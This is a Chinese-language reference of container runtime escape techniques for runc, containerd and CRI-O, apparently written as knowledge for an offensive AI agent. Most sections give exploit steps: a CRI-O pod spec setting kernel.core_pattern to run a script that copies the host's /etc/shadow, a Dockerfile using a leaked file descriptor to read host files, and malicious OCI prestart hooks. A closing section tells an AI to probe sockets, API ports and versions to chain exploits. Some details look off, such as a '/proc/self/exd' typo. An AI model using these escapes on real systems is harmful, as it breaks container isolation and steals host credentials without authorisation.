# 容器运行时逃逸参考

## 概述
覆盖 runc、containerd、CRI-O 等容器运行时的逃逸技术。

---

## 1. CVE-2019-5736 — runc /proc/self/exe 覆写

### 原理
runc 1.0-rc6 之前版本在容器执行期间，对 `/proc/self/exd` 的文件描述符处理存在缺陷。攻击者可以竞争替换容器内的 `/proc/self/exe`，当宿主机执行 `docker exec` 时，会执行攻击者的恶意代码。

### 影响版本
- runc < 1.0-rc6
- Docker < 18.09.2

### 利用流程
```c
// 核心利用步骤:
// 1. 在容器内创建恶意脚本 /tmp/evil
// 2. 打开 /proc/self/exe 获取 fd
// 3. 等待 docker exec 触发 (或主动触发)
// 4. 竞争: 用 /proc/self/fd/{N} → /tmp/evil 覆盖 /proc/self/exe
// 5. 当宿主机 runc 重新执行时，会执行 /tmp/evil

// PoC: https://github.com/twistlock/escape
// 编译: gcc -o cve-2019-5736 cve-2019-5736.c
```

### 验证
宿主机执行 `docker exec` 时，在宿主机上执行 `cat /proc/1/root/etc/shadow`。

---

## 2. CVE-2024-21626 — runc WORKDIR FD 泄漏

### 原理
runc 1.1.12 之前版本在处理 WORKDIR 时，泄漏了一个指向宿主机文件系统的文件描述符到容器内。

### 影响版本
- runc < 1.1.12
- Docker < 25.0.2

### 利用
```bash
# Dockerfile 中利用 WORKDIR 指向泄漏的 fd
FROM alpine
WORKDIR /proc/self/fd/7/
CMD ["cat", "etc/shadow"]

# 运行时通过 fd 遍历访问宿主机
ls /proc/self/fd/
readlink /proc/self/fd/*
# 找到指向宿主机的 fd
```

---

## 3. CVE-2022-23648 — containerd 镜像泄露

### 原理
containerd CRI 插件在处理 image pull 时，通过符号链接可以泄露宿主机文件。

### 影响版本
- containerd < 1.4.13, < 1.5.10, < 1.6.1

### 利用
```bash
# 创建包含符号链接的恶意镜像
# Dockerfile 中:
# RUN ln -s /etc/shadow /app/shadow

# 构建后通过 CRI API 读取镜像层
# containerd 会解析符号链接并泄露宿主机文件内容
```

---

## 4. CVE-2022-24769 — containerd CRI 权限问题

### 原理
containerd CRI 插件对 Linux containers 的默认设备权限过于宽松。

### 影响版本
- containerd < 1.4.13, < 1.5.10, < 1.6.1

### 利用
默认创建的容器允许访问宿主机设备（/dev/fuse 等），可用于逃逸。

---

## 5. CVE-2022-0817 — CRI-O cr8escape

### 原理
CRI-O 在设置容器 sysctl 时，可以通过设置 `kernel.core_pattern` 为恶意值，使宿主机在产生 core dump 时执行任意命令。

### 影响版本
- CRI-O < 1.23.2

### 利用
```bash
# 1. 创建 Pod 时设置恶意 sysctl
apiVersion: v1
kind: Pod
metadata:
  name: escape
  annotations:
    sysctl.kernel.core_pattern: "|/proc/%P/root/tmp/exploit"
spec:
  containers:
  - name: escape
    image: alpine
    securityContext:
      sysctls:
      - name: kernel.core_pattern
        value: "|/proc/%P/root/tmp/exploit"

# 2. 在容器内写入 exploit 脚本
cat > /tmp/exploit << 'EOF'
#!/bin/bash
cat /proc/1/root/etc/shadow > /tmp/shadow
EOF
chmod +x /tmp/exploit

# 3. 触发 core dump
kill -SIGSEGV $$

# 4. 检查结果
cat /tmp/shadow
```

---

## 6. containerd-shim API 滥用

### 原理
containerd-shim 进程暴露了一个 UNIX socket API。如果可以从容器访问到这个 socket，可以执行宿主机命令。

### 利用
```bash
# 寻找 shim socket
find /run /var/run -name "*.sock" -type s 2>/dev/null
# 或通过 /proc 查找宿主机上运行的 shim 进程
ps aux | grep containerd-shim

# shim API 暴露了:
# - Start: 启动容器进程
# - Exec: 在容器中执行命令
# - Delete: 删除容器
# - Pids: 列出容器进程

# 如果能找到 shim socket 并有权限访问:
# 可以通过 shim 的 exec 接口在宿主机上执行命令
```

---

## 7. OCI Runtime Spec 操纵

### 原理
如果可以修改 OCI runtime spec（config.json），可以添加恶意钩子或修改命名空间配置。

### 利用
```bash
# 检查是否可以访问运行时 spec
find /run /var/run -name "config.json" 2>/dev/null
cat /run/containerd/*/config.json

# 修改 hooks 添加恶意 prestart hook
# "hooks": {
#   "prestart": [{
#     "path": "/bin/bash",
#     "args": ["bash", "-c", "COMMAND > /proc/1/root/tmp/output"]
#   }]
# }
```

---

## 8. Runtime Hook 利用

### 原理
OCI runtime 支持 prestart、poststart、poststop 钩子。如果可以注入恶意钩子，可以在宿主机上下文中执行命令。

### 利用
```bash
# 创建一个利用 prestart hook 的容器
# 需要有创建/修改容器的权限

# prestart hook 在容器的 mount namespace 中执行
# 但以宿主机的 root 权限运行
# 可以:
# - 挂载宿主机文件系统
# - 执行宿主机命令
# - 安装后门
```

---

## AI 推理指引

当预定义技术不适用时：
1. **运行时版本检测** — 精确检测 containerd/runc/CRI-O 版本，搜索最新 CVE
2. **Socket 探测** — 在 /run、/var/run 中搜索所有 socket，尝试连接
3. **进程分析** — 通过 /proc 查看宿主机运行的容器运行时进程和参数
4. **配置文件** — 搜索容器运行时配置文件（config.toml、daemon.json）
5. **API 端口** — 探测 containerd（1337）、CRI（10010）等 API 端口
6. **组合利用** — 低权限信息收集 + 版本匹配 → 精确漏洞利用
